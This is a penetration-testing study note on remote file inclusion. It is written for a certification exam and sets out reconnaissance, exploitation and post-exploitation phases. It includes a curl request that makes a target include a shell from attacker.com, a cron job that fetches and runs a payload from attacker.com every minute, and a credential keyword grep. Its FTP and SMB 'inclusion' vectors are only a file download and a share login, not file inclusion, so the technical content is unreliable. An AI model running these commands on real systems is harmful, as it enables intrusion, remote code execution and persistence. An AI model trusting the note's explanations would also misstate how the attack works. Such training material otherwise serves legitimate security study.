```markdown
---
tags:
  - cpts
  - penetration-testing
  - rfi-protocols
date: "2023-11-08"
status: complete
difficulty: intermediate
---

# RFI Protocols - HTTP, FTP, SMB Remote File Inclusion for Direct RCE

> **🎯 Objective:** Understand and exploit remote file inclusion (RFI) vulnerabilities using HTTP, FTP, and SMB protocols to achieve direct remote code execution (RCE).

---

## 📋 Overview

Remote File Inclusion (RFI) is a web application vulnerability that allows an attacker to include files from external sources. This can be exploited via various protocols such as HTTP, FTP, and SMB to execute arbitrary code on the server.

**Key Concepts:**
- Remote File Inclusion
- Protocol Exploitation
- Direct RCE

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sC -sV <TARGET_IP>
```

### Service-Specific Enumeration
```bash
curl http://<TARGET_IP>/path/to/vulnerable/script.php?file=http://attacker.com/shell.php
ftp -inv <TARGET_IP> <<EOF
user anonymous
pass anonymous
get /etc/passwd
EOF
smbclient //TARGET_IP/share -U user%password
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `shell.php` | PHP shell for RCE |
| `web.config` | Configuration file with sensitive data |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| RFI via HTTP | Full control over server | Critical |
| RFI via FTP | Access to sensitive files | High |
| RFI via SMB | Direct file access and execution | High |

### Misconfiguration Checklist
- [ ] Insecure `include` directives in PHP scripts
- [ ] Unrestricted file upload functionality
- [ ] Missing input validation for user-supplied paths

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: RFI via HTTP
```bash
curl http://<TARGET_IP>/path/to/vulnerable/script.php?file=http://attacker.com/shell.php
```

### Attack Vector 2: RFI via FTP
```bash
ftp -inv <TARGET_IP> <<EOF
user anonymous
pass anonymous
get /etc/passwd
EOF
```

### Attack Vector 3: RFI via SMB
```bash
smbclient //TARGET_IP/share -U user%password
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
whoami && id
sudo -l
find / -name "*.sh" -exec chmod +x {} \;
./exploit.sh
```

### Persistence & Lateral Movement
```bash
echo '*/1 * * * * wget http://attacker.com/persist.php; php persist.php' > /etc/cron.d/persist
crontab -l
ssh-copy-id user@<TARGET_IP>
ssh user@<TARGET_IP> -i ~/.ssh/id_rsa
```

---

## 🗺️ Exam Mental Model

```text
RFI Protocols -> HTTP, FTP, SMB -> Direct RCE
```

> [!SUCCESS] RFI Protocol Rule of Thumb
> Always check for insecure `include` directives and unvalidated file uploads.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| RFI via HTTP | WAF rules to block suspicious requests | Input validation, secure coding practices |
| RFI via FTP | Intrusion detection systems (IDS) for anomalous FTP activity | Least privilege access controls |
| RFI via SMB | Network monitoring and logging | Secure file permissions |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Insecure `include` directives can lead to RFI vulnerabilities.
> 2. Use WAF rules and input validation to mitigate HTTP-based RFI attacks.
> 3. Implement secure coding practices and least privilege access controls for FTP and SMB.

---

## 🔗 Related Topics

- [[web-application-security]]
- [[php-vulnerabilities]]
- [[network-exploitation]]

---

## 🧪 Practice

- [ ] HTB Room: `rfi-lab`
- [ ] CTF Challenge: `pwnable-rfi`
- [ ] Reproduce exploit manually without tools
```